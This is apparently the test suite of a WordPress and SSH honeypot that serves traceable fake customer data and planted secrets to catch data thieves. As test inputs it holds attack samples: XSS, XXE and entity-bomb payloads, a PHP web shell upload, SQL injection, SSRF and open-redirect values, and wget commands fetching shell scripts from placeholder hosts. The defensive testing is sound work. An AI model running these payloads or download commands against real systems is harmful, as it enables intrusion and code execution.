"""Tests that back up the claims in DESIGN.md.

If an interviewer asks "how do you know?", the answer is one of these tests.
"""
import csv
import gzip
import io
import json
import os
import re
import subprocess
import sys
import tarfile
import time
import xml.etree.ElementTree as ET
import zipfile

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from honeytrail import attack  # noqa: E402
from honeytrail.app import CSV_PATHS, FOLDERS, PACKED_SQL_PATHS, SQL_PATHS, create_app  # noqa: E402
from honeytrail.config import Config  # noqa: E402
from honeytrail.datagen import Store, phpass_hash, planted_secrets  # noqa: E402
from honeytrail.eventlog import password_fields  # noqa: E402

DOMAIN = "lakeshoremail.test"


def make_cfg(tmp_path, **over):
    cfg = Config()
    cfg.secret = "test-secret"
    cfg.trap_domains = [DOMAIN]
    cfg.customers = 2000
    cfg.flood_per_dump = 1000
    cfg.control_addresses = 300
    cfg.canary_accounts = 20
    cfg.event_log = str(tmp_path / "events.jsonl")
    cfg.state_db = str(tmp_path / "state.sqlite3")
    for k, v in over.items():
        setattr(cfg, k, v)
    return cfg


@pytest.fixture
def env(tmp_path):
    cfg = make_cfg(tmp_path)
    app = create_app(cfg)
    ext = app.extensions["honeytrail"]

    def events(kind=None):
        rows = [json.loads(line) for line in open(cfg.event_log)]
        return [r for r in rows if kind is None or r["event"] == kind]
    return app.test_client(), ext, cfg, events


# ---------------------------------------------------------------- fake data safety
def test_no_real_person_data(tmp_path):
    store = Store(make_cfg(tmp_path))
    for c in store.customers:
        assert c.email.endswith("@" + DOMAIN), "every email must be on a domain we own"
        assert re.fullmatch(r"\(\d{3}\) 555-01\d\d", c.phone), "phones must be in the fictional 555-01XX block"
    assert len({c.email for c in store.customers}) == len(store.customers), "emails are unique"


def test_dump_contains_no_ssn_or_card_numbers(env):
    client, *_ = env
    body = client.get("/backup.sql").data.decode()
    assert not re.search(r"\b\d{3}-\d{2}-\d{4}\b", body), "no SSN-shaped values"
    assert not re.search(r"\b(?:\d[ -]?){13,16}\b", body), "no card-number-shaped values"


def test_data_is_deterministic_and_secret_keyed(tmp_path):
    a = Store(make_cfg(tmp_path))
    b = Store(make_cfg(tmp_path))
    c = Store(make_cfg(tmp_path, secret="other-secret"))
    assert [x.email for x in a.customers] == [x.email for x in b.customers]
    assert [x.email for x in a.customers] != [x.email for x in c.customers], \
        "someone reading the public code can't predict the data without the secret"


def test_controls_never_appear_in_any_download(tmp_path):
    store = Store(make_cfg(tmp_path))
    controls = set(store.controls)
    for dump in ("a1", "b2", "c3"):
        assert not controls & {c.email for c in store.rows_for(dump)}


def test_every_download_is_brand_new_people(tmp_path):
    store = Store(make_cfg(tmp_path))
    one, two = store.rows_for("dumpone"), store.rows_for("dumptwo")
    new1 = {c.email for c in one if c.kind == "marker"}
    new2 = {c.email for c in two if c.kind == "marker"}
    assert len(new1) == len(new2) == store.cfg.flood_per_dump
    assert not new1 & new2, "no fake person appears in two downloads"
    assert not new1 & {c.email for c in store.customers}
    assert [c.email for c in store.rows_for("dumpone")] == [c.email for c in one], "same dump id rebuilds the same people"
    assert {c.email for c in store.canaries} <= {c.email for c in one}, "crackable accounts are in every download"
    assert len({c.id for c in one}) == len(one) and len({c.login for c in one}) == len(one)
    for c in one:
        assert c.email.endswith("@" + DOMAIN) and re.fullmatch(r"\(\d{3}\) 555-01\d\d", c.phone)


def test_fake_hashes_have_the_right_shape(tmp_path):
    for c in Store(make_cfg(tmp_path)).flood_for("x")[:300]:
        assert re.fullmatch(r"\$P\$B[./0-9A-Za-z]{30}|\$wp\$2y\$10\$[./0-9A-Za-z]{53}", c.pass_hash)


def test_all_customer_files_flood_and_trace(env):
    client, ext, cfg, events = env
    for i, p in enumerate(["/customers.csv", "/orders.csv", "/newsletter.csv", "/backup.sql",
                           "/wp-content/uploads/backups/copperwick-db-2025-11-02.sql.gz"]):
        ip = f"203.0.113.{i}"
        r = client.get(p, environ_base={"REMOTE_ADDR": ip})
        body = gzip.decompress(r.data).decode() if p.endswith(".gz") else r.data.decode()
        emails = {e for e in re.findall(r"[\w.]+@" + re.escape(DOMAIN), body)} - set(ext["store"].by_email)
        assert len(emails) >= cfg.flood_per_dump and r.headers["X-Ht-People"] == str(cfg.flood_per_dump)
        assert not emails & set(ext["store"].controls)
        dump = ext["state"].dump_for_marker(next(e for e in emails if e[0] != "o"))
        assert ext["state"].dump_info(dump)["ip"] == ip
    assert ext["state"].people_released() == 5 * cfg.flood_per_dump


def test_packed_dumps_and_guessable_names_flood_too(env):
    client, ext, cfg, events = env
    for i, (path, how) in enumerate([*PACKED_SQL_PATHS.items(), *((p, None) for p in SQL_PATHS)]):
        r = client.get(path, environ_base={"REMOTE_ADDR": f"203.0.113.{i}"})
        assert r.status_code == 200 and r.headers["X-Ht-People"] == str(cfg.flood_per_dump), path
        if how == "gz":
            body = gzip.decompress(r.data)
        elif how == "zip":
            body = zipfile.ZipFile(io.BytesIO(r.data)).read("database.sql")
        elif how in ("tgz", "tar"):
            body = tarfile.open(fileobj=io.BytesIO(r.data)).extractfile("database.sql").read()
        else:
            body = r.data
        assert body.startswith(b"-- MySQL dump") and len(body) > 10000, path
    # nginx treats customer files by extension, so every name must be covered.
    conf = open(os.path.join(ROOT, "deploy", "nginx.conf")).read()
    slow = re.search(r"location ~\* (\S+) \{", conf).group(1)
    assert all(re.search(slow, p) for p in [*PACKED_SQL_PATHS, *SQL_PATHS, *CSV_PATHS])


def test_believable_names_flood_and_nonsense_does_not(env):
    from honeytrail.app import guessed_file
    client, ext, cfg, events = env
    good = {"/old/site-2024.zip": "sql", "/db_backup.sql.gz": "sql", "/copperwickcandles.com.zip": "sql", "/clients_2025.csv": "csv",
            "/wp-content/backups/Full-Backup.tar.gz": "sql", "/email-list.csv": "newsletter", "/all/orders-export.csv": "orders",
            "/backup.rar": "sql", "/backup.7z": "sql", "/old/site.tar": "sql", "/backup.sql.bak": "sql", "/db.gz": "sql",
            "/1.zip": "sql", "/2024.zip": "sql", "/2025-11-02.sql": "sql", "/20251102.tar.gz": "sql"}
    slow = re.search(r"location ~\* (\S+) \{", open(os.path.join(ROOT, "deploy", "nginx.conf")).read()).group(1)
    assert all(re.search(slow, p) for p in good), "nginx must treat every one as a customer file"
    for i, (path, kind) in enumerate(good.items()):
        r = client.get(path, environ_base={"REMOTE_ADDR": f"203.0.113.{i}"})
        assert (r.status_code, r.headers.get("X-Ht-People")) == (200, str(cfg.flood_per_dump)), path
        assert events("loot_issued")[-1]["kind"] == kind, path
    for path in ("/qwzxv.zip", "/12345.sql", "/99.zip", "/2024-99.zip", "/index.php.bak", "/backup.php", "/jquery.min.js.zip", "/wp-content/plugins/akismet.zip", "/.env.zip"):
        assert client.get(path).status_code == 404, path
    start = time.time()
    for path in ("/" + "1" * 190 + ".zip", "/" + "wpdb" * 45 + ".zipx", "/" + "backup-" * 27, "/a" * 90 + ".sql"):
        guessed_file(path)
    assert time.time() - start < 0.05, "a crafted name can't tie up the server"


def test_archives_open_whatever_they_are_called(env):
    client, ext, cfg, events = env
    for path in ("/backup.rar", "/backup.7z", "/backup.zip"):
        assert zipfile.ZipFile(io.BytesIO(client.get(path).data)).read("database.sql").startswith(b"-- MySQL dump"), path
    assert tarfile.open(fileobj=io.BytesIO(client.get("/backup.tar").data), mode="r:").getnames() == ["database.sql"]
    assert gzip.decompress(client.get("/db.gz").data).startswith(b"-- MySQL dump")
    assert client.get("/backup.sql.bak").data.startswith(b"-- MySQL dump")


def test_the_logins_bots_try_most_lead_to_the_export(env):
    client, ext, cfg, events = env
    slugs = {u["slug"] for u in client.get("/wp-json/wp/v2/users").json}
    assert slugs <= set(cfg.weak_usernames), "every username the shop gives away can be guessed into"
    for user in (*slugs, "Copperwick", "shopmanage", "admin"):
        for pw in ("password", "pass", "admin", "admin123"):
            r = client.post("/wp-login.php", data={"log": user, "pwd": pw})
            assert (r.status_code, r.headers["Location"]) == (302, "/wp-admin/"), (user, pw)
    export = re.search(r'href="([^"]+action=export)"', client.get("/wp-admin/").data.decode()).group(1)
    assert client.get(export.replace("&amp;", "&")).headers["X-Ht-People"] == str(cfg.flood_per_dump)
    assert client.post("/wp-login.php", data={"log": "admin", "pwd": "letmein"}).status_code == 200, "not everything works"
    assert client.post("/wp-login.php", data={"log": "bob", "pwd": "password"}).status_code == 200


def test_common_shop_passwords_on_ssh_are_not_tracker_hits(env):
    from types import SimpleNamespace
    from honeytrail.eventlog import pw_hmac, pw_key
    from stats.build_stats import ssh_tracker_rows
    client, ext, cfg, events = env
    geo = SimpleNamespace(lookup=lambda ip: {"country_name": "Unknown"})

    def hits(passwords):
        tried = [("2026-12-24T00:00:00Z", "203.0.113.7", pw_hmac(pw_key(cfg.secret), p)) for p in passwords]
        return [r["tracker"] for r in ssh_tracker_rows(SimpleNamespace(login_rows=tried), cfg, cfg.state_db, {}, geo)]
    assert hits(cfg.common_passwords) == [], "everybody tries these, so they prove nothing"
    assert hits(["copperwick2019"]) == ["shop_admin_password_on_ssh"]


def xmlrpc_body(method, *params):
    def value(p):
        if isinstance(p, list):
            return "<array><data>" + "".join(f"<value>{value(x)}</value>" for x in p) + "</data></array>"
        if isinstance(p, dict):
            return "<struct>" + "".join(f"<member><name>{k}</name><value>{value(v)}</value></member>"
                                        for k, v in p.items()) + "</struct>"
        return f"<string>{p}</string>"
    return (f'<?xml version="1.0"?><methodCall><methodName>{method}</methodName><params>'
            + "".join(f"<param><value>{value(p)}</value></param>" for p in params) + "</params></methodCall>")


def test_every_xmlrpc_login_is_seen_whichever_call_carries_it(env):
    from honeytrail.app import XMLRPC_LOGINS
    client, ext, cfg, events = env

    def attempts(body):
        before = len(events("login_attempt"))
        r = client.post("/xmlrpc.php", data=body, content_type="text/xml")
        ET.fromstring(r.data)   # always well-formed XML
        return [e["success"] for e in events("login_attempt")[before:]], r.data
    client.get("/")   # so the log exists
    for m in sorted(XMLRPC_LOGINS):
        who = [] if m in ("wp.getUsersBlogs", "metaWeblog.getUsersBlogs") else ["1"]
        tried, body = attempts(xmlrpc_body(m, *who, "admin", "nope"))
        assert tried == [False] and b"Incorrect username or password" in body, m
        tried, body = attempts(xmlrpc_body(m, *who, "shopmanager", "password"))
        assert tried == [True] and b"Incorrect username" not in body, m
    call = {"methodName": "wp.getUsersBlogs", "params": ["admin", "nope"]}
    wrapped = {"methodName": "wp.getUsersBlogs", "params": [["admin", "nope"]]}
    assert attempts(xmlrpc_body("system.multicall", [call, wrapped]))[0] == [False, False]
    assert attempts("\n  " + xmlrpc_body("wp.getUsersBlogs", "admin", "nope"))[0] == [False]


def test_open_customer_api_floods_once(env):
    client, ext, cfg, events = env
    assert "/wc/v3/customers" in client.get("/wp-json/").json["routes"]
    who = {"environ_base": {"REMOTE_ADDR": "203.0.113.50"}}
    r = client.get("/wp-json/wc/v3/customers?per_page=100", **who)
    people = r.json
    emails = {p["email"] for p in people} - set(ext["store"].by_email)
    assert len(emails) == cfg.flood_per_dump and r.headers["X-Ht-People"] == str(cfg.flood_per_dump)
    assert client.get("/wp-json/wc/v3/customers?page=2", **who).json == []
    assert client.get("/?rest_route=/wc/v3/customers", **who).json == people, "same visitor, same people"
    assert ext["state"].dump_info(ext["state"].dump_for_marker(next(iter(emails))))["ip"] == "203.0.113.50"
    assert [e["new_dump"] for e in events("loot_issued")] == [True, False]


def test_every_link_we_plant_leads_to_a_customer_file(env):
    client, ext, cfg, events = env
    real = {*SQL_PATHS, *PACKED_SQL_PATHS, *CSV_PATHS}
    for folder in FOLDERS:
        assert client.get(folder.rstrip("/")).status_code == 301
        names = re.findall(r'<a href="([^"]+)"', client.get(folder).data.decode())
        assert all(folder + n in real for n in names if "." in n.strip("./")), folder
    for page in ("/", "/.env", "/wp-config.php.bak", "/wp-content/debug.log"):
        links = re.findall(r"/wp-content/uploads/[\w./-]+\.(?:csv|sql\.gz)", client.get(page).data.decode())
        assert links and set(links) <= real, page
    robots = client.get("/robots.txt").data.decode()
    assert all(any(f.startswith(d) for d in re.findall(r"Disallow: (\S+)", robots)) for f in FOLDERS), \
        "honest crawlers are told to stay out, so they are not counted as thieves"


def test_one_scanner_trying_many_names_is_one_download(env):
    client, ext, cfg, events = env
    for p in ("/backup.sql", "/dump.zip", "/site.tar.gz", "/wp-snapshots/database.sql"):
        client.get(p, environ_base={"REMOTE_ADDR": "203.0.113.9"})
    assert [e["new_dump"] for e in events("loot_issued")] == [True, False, False, False]


def test_transfer_caps_and_head_requests(env):
    client, ext, cfg, events = env
    assert client.head("/backup.sql").status_code == 200
    assert not events("loot_issued"), "a HEAD request takes nothing"
    cfg.downloads_per_ip = 2
    codes = [client.get("/customers.csv", environ_base={"REMOTE_ADDR": "203.0.113.1"}).status_code for _ in range(3)]
    assert codes == [200, 200, 503]
    cfg.daily_bytes = 1
    assert client.get("/customers.csv", environ_base={"REMOTE_ADDR": "203.0.113.2"}).status_code == 503
    assert client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.2"}).status_code == 200


def test_released_counts_each_download_once(tmp_path):
    from stats.build_stats import released
    base = {"ts": "2026-12-23T00:00:00+00:00", "ip": "203.0.113.5", "status": 200, "people": "25000"}
    rows = [{**base, "dump": "a", "done": "OK"}, {**base, "dump": "a", "done": "OK"}, {**base, "dump": "b", "done": ""},
            {**base, "dump": "c", "done": "OK", "ip": "127.0.0.1"}, {**base, "dump": "", "people": "", "done": "OK"}]
    p = tmp_path / "access.jsonl"
    p.write_text("\n".join(json.dumps(r) for r in rows))
    out = released([str(p)], None, [])
    assert out["people"] == 25000 and out["files"] == 1 and out["partial"] == 0


def test_partial_downloads_count_only_people_actually_sent(env, tmp_path):
    from stats.build_stats import SEND_BUFFER, people_in, released
    client, ext, cfg, _ = env
    for path in ("/customers.csv", "/backup.sql"):
        r = client.get(path, environ_base={"REMOTE_ADDR": "203.0.113.7"})
        start, end = map(int, r.headers["X-Ht-Span"].split("-"))
        ours = set(ext["store"].by_email)
        for cut in (0, start, (start + end) // 2, end, len(r.data)):
            e = {"people": r.headers["X-Ht-People"], "span": r.headers["X-Ht-Span"], "bytes": cut + SEND_BUFFER, "done": ""}
            really = len(set(re.findall(r"[\w.]+@" + re.escape(DOMAIN), r.data[:cut].decode())) - ours)
            assert abs(people_in(e) - really) <= cfg.flood_per_dump * 0.03, (path, cut)
        assert people_in({**e, "bytes": SEND_BUFFER}) == 0, "what may still be in our own buffer is not counted"
    assert client.get("/dump.zip").headers["X-Ht-Span"] == "" and people_in({"people": "10", "span": "", "bytes": 9e9}) == 0
    base = {"ts": "2026-12-23T00:00:00+00:00", "ip": "203.0.113.5", "status": 200, "people": "1000", "span": "0-1000000",
            "dump": "a"}
    rows = [{**base, "done": "", "bytes": 500000 + SEND_BUFFER}, {**base, "done": "", "bytes": 100000 + SEND_BUFFER}]
    p = tmp_path / "a.jsonl"
    p.write_text("\n".join(json.dumps(r) for r in rows))
    out = released([str(p)], None, [])
    assert (out["people"], out["files"], out["partial"]) == (500, 0, 1)


def test_canary_hashes_are_real_wordpress_hashes(tmp_path):
    from passlib.hash import phpass
    store = Store(make_cfg(tmp_path))
    c = store.canaries[0]
    assert c.pass_hash.startswith("$P$B")
    assert phpass.verify(c.canary_password, c.pass_hash), "crackable canary hash must be valid phpass"
    assert phpass_hash("x", "abcdefgh") == phpass.using(salt="abcdefgh", rounds=13).hash("x")


# ---------------------------------------------------------------- attacker input handling
def test_reflected_input_is_escaped(env):
    client, *_ = env
    r = client.post("/wp-login.php", data={"log": "<script>alert(1)</script>", "pwd": "x"})
    assert b"<script>alert(1)</script>" not in r.data
    assert b"&lt;script&gt;" in r.data


def test_xml_entity_attacks_rejected(env):
    client, *_ = env
    bomb = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;">]>'
            '<methodCall><methodName>&b;</methodName></methodCall>')
    assert b"parse error" in client.post("/xmlrpc.php", data=bomb, content_type="text/xml").data
    xxe = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>'
           '<methodCall><methodName>&e;</methodName></methodCall>')
    r = client.post("/xmlrpc.php", data=xxe, content_type="text/xml")
    assert b"root:" not in r.data


def test_uploads_are_hashed_not_saved(env, tmp_path):
    client, ext, cfg, events = env
    client.post("/wp-login.php", data={"log": "admin", "pwd": "admin123"})
    client.post("/wp-admin/update.php?action=upload-plugin",
                data={"pluginzip": (io.BytesIO(b"<?php system($_GET['c']);"), "shell.php")},
                content_type="multipart/form-data")
    for root, _, files in os.walk(tmp_path):
        for name in files:
            assert b"system($_GET" not in open(os.path.join(root, name), "rb").read(), "upload content never saved"
    up = events("upload_attempt")[-1]
    assert up["filename"] == "shell.php" and len(up["sha256"]) == 64


def test_pingback_is_never_fetched(env, monkeypatch):
    client, ext, cfg, events = env
    import socket
    def boom(*a, **k):
        raise AssertionError("the honeypot must never open outbound connections")
    monkeypatch.setattr(socket, "create_connection", boom)
    monkeypatch.setattr(socket.socket, "connect", boom)
    xml = ("<?xml version='1.0'?><methodCall><methodName>pingback.ping</methodName><params>"
           "<param><value><string>http://victim.example/</string></value></param>"
           "<param><value><string>http://127.0.0.1/?p=1</string></value></param></params></methodCall>")
    client.post("/xmlrpc.php", data=xml, content_type="text/xml")
    assert events("pingback_attempt")[-1]["source_url"] == "http://victim.example/"


def test_no_open_redirect(env):
    client, *_ = env
    r = client.post("/wp-login.php", data={"log": "admin", "pwd": "admin123", "redirect_to": "https://evil.example/"})
    assert r.headers["Location"].endswith("/wp-admin/")


def test_log_lines_survive_hostile_input(env):
    client, ext, cfg, events = env
    client.get("/x", environ_base={"HTTP_USER_AGENT": "bad\x1b[31mline\x00" + "A" * 5000})
    rows = events("http_request")
    assert len(rows[-1]["ua"]) < 600 and "\x1b" not in rows[-1]["ua"] and "\x00" not in rows[-1]["ua"]


# ---------------------------------------------------------------- privacy of what bots send
def test_uncommon_passwords_are_never_stored_in_plain_text():
    f = password_fields("k", "my-real-bank-password-77")
    assert "pw" not in f and len(f["pw_hmac"]) == 20
    assert password_fields("k", "123456")["pw"] == "123456"
    assert password_fields("k", "planted!", planted=True)["pw"] == "planted!"


def test_login_log_keeps_rare_passwords_hashed(env):
    client, ext, cfg, events = env
    client.post("/wp-login.php", data={"log": "jane@example.com", "pwd": "Correct-Horse-91"})
    row = events("login_attempt")[-1]
    assert "pw" not in row and "Correct-Horse-91" not in json.dumps(events())


# ---------------------------------------------------------------- trackers fire
def test_planted_secret_reuse_traces_back_to_download(env):
    client, ext, cfg, events = env
    env_file = client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.7"}).data.decode()
    pw = re.search(r"^DB_PASSWORD=(.+)$", env_file, re.M).group(1)
    client.post("/wp-login.php", data={"log": "admin", "pwd": pw}, environ_base={"REMOTE_ADDR": "198.51.100.9"})
    hit = [h for h in events("tracker_hit") if h["tracker"] == "planted_secret_reused"][-1]
    assert hit["issued_to_ip"] == "203.0.113.7" and hit["confidence"] == "high"


def test_each_downloader_gets_different_secrets(env):
    client, *_ = env
    a = client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.1"}).data
    b = client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.2"}).data
    again = client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.1"}).data
    assert a != b and a == again


def test_marker_account_login_traces_to_download(env):
    client, ext, cfg, events = env
    client.get("/backup.sql", environ_base={"REMOTE_ADDR": "203.0.113.50"})
    dump = next(iter(ext["state"].all_dumps()))
    marker = ext["store"].flood_for(dump)[0].email
    client.post("/wp-login.php", data={"log": marker, "pwd": "anything"})
    hit = [h for h in events("tracker_hit") if h["tracker"] == "marker_account_used"][-1]
    assert hit["issued_to_ip"] == "203.0.113.50"


def test_cracked_canary_detected(env):
    client, ext, cfg, events = env
    c = ext["store"].canaries[0]
    client.post("/xmlrpc.php", content_type="text/xml", data=(
        "<?xml version='1.0'?><methodCall><methodName>wp.getUsersBlogs</methodName><params>"
        f"<param><value><string>{c.login}</string></value></param>"
        f"<param><value><string>{c.canary_password}</string></value></param></params></methodCall>"))
    assert any(h["tracker"] == "cracked_canary_password" for h in events("tracker_hit"))


def test_email_classifier(tmp_path):
    store = Store(make_cfg(tmp_path))
    marker = store.flood_for("zz")[0].email
    assert store.classify_email(store.customers[0].email)[0] == "stable"
    assert store.classify_email(store.controls[0])[0] == "control"
    assert store.classify_email(marker, {marker: "zz"}.get) == ("marker", "zz")
    assert store.classify_email(f"info@{DOMAIN}")[0] == "other_ours"
    assert store.classify_email("someone@gmail.com")[0] == "foreign"


# ---------------------------------------------------------------- realism
def test_looks_like_wordpress(env):
    client, *_ = env
    home = client.get("/")
    assert b'name="generator" content="WordPress' in home.data
    assert home.headers["X-Powered-By"].startswith("PHP/")
    assert client.get("/xmlrpc.php").data == b"XML-RPC server accepts POST requests only."
    assert client.get("/wp-json/wp/v2/users").json[0]["slug"] == "copperwick"
    assert client.get("/wp-config.php").data == b""
    gz = client.get("/wp-content/uploads/backups/copperwick-db-2025-11-02.sql.gz").data
    assert gzip.decompress(gz).startswith(b"-- MySQL dump")


def test_attack_tagging():
    assert "T1190" in attack.classify("/index.php", "id=1'%20UNION%20SELECT%201,2--", "Mozilla/5.0")
    assert "T1552.001" in attack.classify("/.env", "", "Mozilla/5.0")
    assert "T1595.002" in attack.classify("/", "", "WPScan v3.8.25")
    assert "T1505.003" in attack.classify("/wp-content/uploads/wso.php", "", "x")
    assert attack.classify("/shop/", "", "Mozilla/5.0 (Windows NT 10.0)") == []


# ---------------------------------------------------------------- public stats
def test_public_stats_hide_ips_and_rare_credentials(env, tmp_path):
    client, ext, cfg, events = env
    for i in range(6):
        client.post("/wp-login.php", data={"log": "admin", "pwd": "123456"}, environ_base={"REMOTE_ADDR": f"203.0.113.{i}"})
    client.post("/wp-login.php", data={"log": "rareuser", "pwd": "password"}, environ_base={"REMOTE_ADDR": "203.0.113.99"})
    sys.argv = ["x"]
    from stats import build_stats
    args = type("A", (), {"events": [cfg.event_log], "state": cfg.state_db, "mail_dir": None, "geoip_city": None,
                          "geoip_asn": None, "launch_at": None})
    stats = build_stats.build(args, cfg)
    text = json.dumps(stats)
    assert "203.0.113." not in text, "no IP addresses in public stats"
    assert [r["label"] for r in stats["top_passwords"]] == ["123456"]
    assert "rareuser" not in text, "a username tried by one IP is not published"


# ---------------------------------------------------------------- dashboard safety
def test_dashboard_never_uses_html_sinks():
    js = open(os.path.join(ROOT, "dashboard", "app.js")).read()
    code = "\n".join(line for line in js.splitlines() if not line.strip().startswith("//"))
    for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function"):
        assert sink not in code, f"{sink} would let attacker text run as code"
    html = open(os.path.join(ROOT, "dashboard", "index.html")).read()
    assert "Content-Security-Policy" in html and "script-src 'self'" in html
    assert "<script>" not in html, "no inline script"


def test_dashboard_dotted_words_all_have_a_meaning():
    js = open(os.path.join(ROOT, "dashboard", "app.js")).read()
    html = open(os.path.join(ROOT, "dashboard", "index.html")).read()
    meanings = set(re.findall(r"^  (\w+): \[", js.split("const TERMS = {")[1].split("\n};")[0], re.M))
    used = set(re.findall(r'data-term="(\w+)"', html)) | (set(re.findall(r"\[\[(\w+)\|", js)))
    assert used and used <= meanings, used - meanings


def test_cloudformation_template_lints():
    r = subprocess.run(["cfn-lint", os.path.join(ROOT, "infra", "honeytrail.yaml")], capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr


def test_planted_secrets_differ_per_dump():
    assert planted_secrets("s", "a")["DB_PASSWORD"] != planted_secrets("s", "b")["DB_PASSWORD"]


def test_stats_ignore_prelaunch_and_local(env):
    client, ext, cfg, events = env
    client.get("/", environ_base={"REMOTE_ADDR": "127.0.0.1"})
    client.get("/", environ_base={"REMOTE_ADDR": "203.0.113.200"})
    from stats import build_stats
    args = type("A", (), {"events": [cfg.event_log], "state": cfg.state_db, "mail_dir": None, "geoip_city": None,
                          "geoip_asn": None, "launch_at": None})
    assert build_stats.build(args, cfg)["totals"]["requests"] == 1
    args.launch_at = "2999-01-01T00:00:00Z"
    assert build_stats.build(args, cfg)["totals"]["requests"] == 0


# ---------------------------------------------------------------- SSH honeypot
def _cowrie(eventid, **kw):
    return {"eventid": eventid, "src_ip": "203.0.113.50", "session": "abc123", **kw}


def test_ssh_plugin_never_keeps_rare_passwords_in_plain_text():
    from honeytrail.cowrie_output import convert
    from honeytrail.eventlog import pw_key
    key = pw_key("test-secret")
    rare = convert(_cowrie("cowrie.login.success", username="root", password="Zq9!uniqueRealLooking"), key)
    common = convert(_cowrie("cowrie.login.failed", username="root", password="123456"), key)
    assert "Zq9" not in json.dumps(rare) and rare["pw_hmac"] and rare["success"] is True
    assert common["pw"] == "123456"
    # Password changes typed into the fake shell are dropped entirely.
    assert convert(_cowrie("cowrie.command.chpasswd", input="root:NewSecret1"), key) is None


def test_ssh_plugin_tags_commands_and_cleans_them():
    from honeytrail.cowrie_output import convert
    from honeytrail.eventlog import pw_key
    ev = convert(_cowrie("cowrie.command.input", input="cd /tmp; wget http://x/y.sh\x1b[2J" + "A" * 2000),
                 pw_key("k"))
    assert "T1105" in ev["techniques"] and "\x1b" not in ev["cmd"] and len(ev["cmd"]) < 600


def test_ssh_config_keeps_plaintext_logs_off_and_forwarding_off():
    import configparser
    c = configparser.ConfigParser(interpolation=None)
    c.read(os.path.join(ROOT, "deploy", "cowrie", "cowrie.cfg"))
    assert c.get("output_jsonlog", "enabled") == "false"
    assert c.get("output_textlog", "enabled") == "false"
    assert c.get("output_honeytrail", "enabled") == "true"
    assert c.get("ssh", "forwarding") == "false"
    assert c.get("honeypot", "hostname") != "svr04", "Cowrie's default hostname is a known giveaway"
    unit = open(os.path.join(ROOT, "deploy", "systemd", "honeytrail-cowrie.service")).read()
    assert "StandardOutput=null" in unit, "Cowrie's own console log contains plain-text passwords"


def test_ssh_lists_are_unique_same_size_and_given_once(env, tmp_path):
    from honeytrail import ssh_lists
    from honeytrail.cowrie_bait import Pool, covered
    _, ext, cfg, _ = env
    for d in ("ready", "given"):
        (tmp_path / "lists" / d).mkdir(parents=True)
    folder, clock = str(tmp_path / "lists"), [1e9]
    assert ssh_lists.top_up(ext["store"], folder, keep=4) == 4 and ssh_lists.top_up(ext["store"], folder, keep=4) == 0
    pool = Pool(folder, now=lambda: clock[0])
    size = pool.size()
    a, again, b = pool.take("203.0.113.1"), pool.take("203.0.113.1"), pool.take("203.0.113.2")
    assert a == again and a[0] != b[0] and len(a[2]) == len(b[2]) == size and len(pool.ready()) == 2
    people = [{r["Email"] for r in csv.DictReader(io.StringIO(x[2].decode()))} - set(ext["store"].by_email) for x in (a, b)]
    assert [len(p) for p in people] == [cfg.flood_per_dump] * 2 and not people[0] & people[1]
    clock[0] += 3601
    assert pool.take("203.0.113.1")[0] not in (a[0], b[0]), "a new hour gets a new list"
    pool.daily_bytes = 1
    assert pool.take("203.0.113.9") is None, "the daily cap holds"
    assert covered({(0, 5), (5, 9), (12, 9)}, 9) and not covered({(0, 5), (6, 9)}, 9) and not covered(set(), 9)


def test_ssh_lists_count_once_and_trace_to_the_thief(env, tmp_path, monkeypatch):
    from honeytrail.cowrie_output import convert
    from stats.build_stats import build
    _, ext, cfg, _ = env
    monkeypatch.setenv("HT_IGNORE_IPS", "192.0.2.1")
    n = cfg.flood_per_dump
    rows = [("opened", "a" * 12, "203.0.113.5", n), ("delivered", "a" * 12, "203.0.113.5", n // 2), ("delivered", "a" * 12, "203.0.113.5", n),
            ("opened", "b" * 12, "203.0.113.6", n), ("opened", "c" * 12, "203.0.113.7", n), ("delivered", "c" * 12, "203.0.113.7", 10),
            ("opened", "d" * 12, "192.0.2.1", n), ("delivered", "d" * 12, "192.0.2.1", n)]
    log = tmp_path / "ssh.jsonl"
    log.write_text("".join(json.dumps(convert({"eventid": "honeytrail.list." + k, "src_ip": ip, "session": "s", "dump": d, "people": p,
                                               "path": "/root/customers.csv"}, b"k" * 32)) + "\n" for k, d, ip, p in rows))
    args = type("A", (), {"events": [str(log)], "state": cfg.state_db, "mail_dir": None, "launch_at": None,
                          "geoip_city": None, "geoip_asn": None})
    for _ in range(2):   # the stats job runs again and again over the same log
        t = build(args, cfg)["totals"]
        assert (t["fake_people_released"], t["people_files_completed"], t["people_files_partial"], t["people_files_started"]) == (n + 10, 1, 1, 3)
    someone = ext["store"].flood_for("a" * 12)[7].email
    assert ext["state"].dump_info(ext["state"].dump_for_marker(someone))["ip"] == "203.0.113.5"


def test_ssh_login_with_planted_secret_traces_to_download(env, tmp_path):
    client, ext, cfg, events = env
    env_file = client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.7"}).data.decode()
    pw = re.search(r"^DB_PASSWORD=(.+)$", env_file, re.M).group(1)
    from honeytrail.cowrie_output import convert
    from honeytrail.eventlog import pw_key
    ssh_log = tmp_path / "ssh.jsonl"
    key = pw_key(cfg.secret)
    with open(ssh_log, "w") as f:
        for i in range(4):
            for e in (_cowrie("cowrie.session.connect", protocol="ssh"),
                      _cowrie("cowrie.command.input", input="wget http://198.51.100.7/bot.sh")):
                e["src_ip"] = f"198.51.100.{i}"
                f.write(json.dumps(convert(e, key)) + "\n")
        f.write(json.dumps(convert(_cowrie("cowrie.login.success", username="root", password=pw), key)) + "\n")
    from stats import build_stats
    args = type("A", (), {"events": [cfg.event_log, str(ssh_log)], "state": cfg.state_db, "mail_dir": None,
                          "geoip_city": None, "geoip_asn": None, "launch_at": None})
    stats = build_stats.build(args, cfg)
    hit = [r for r in stats["trackers"]["recent"] if r["tracker"] == "planted_secret_reused_ssh"]
    assert hit and hit[0]["confidence"] == "high" and hit[0]["issued_path"] == "/.env"
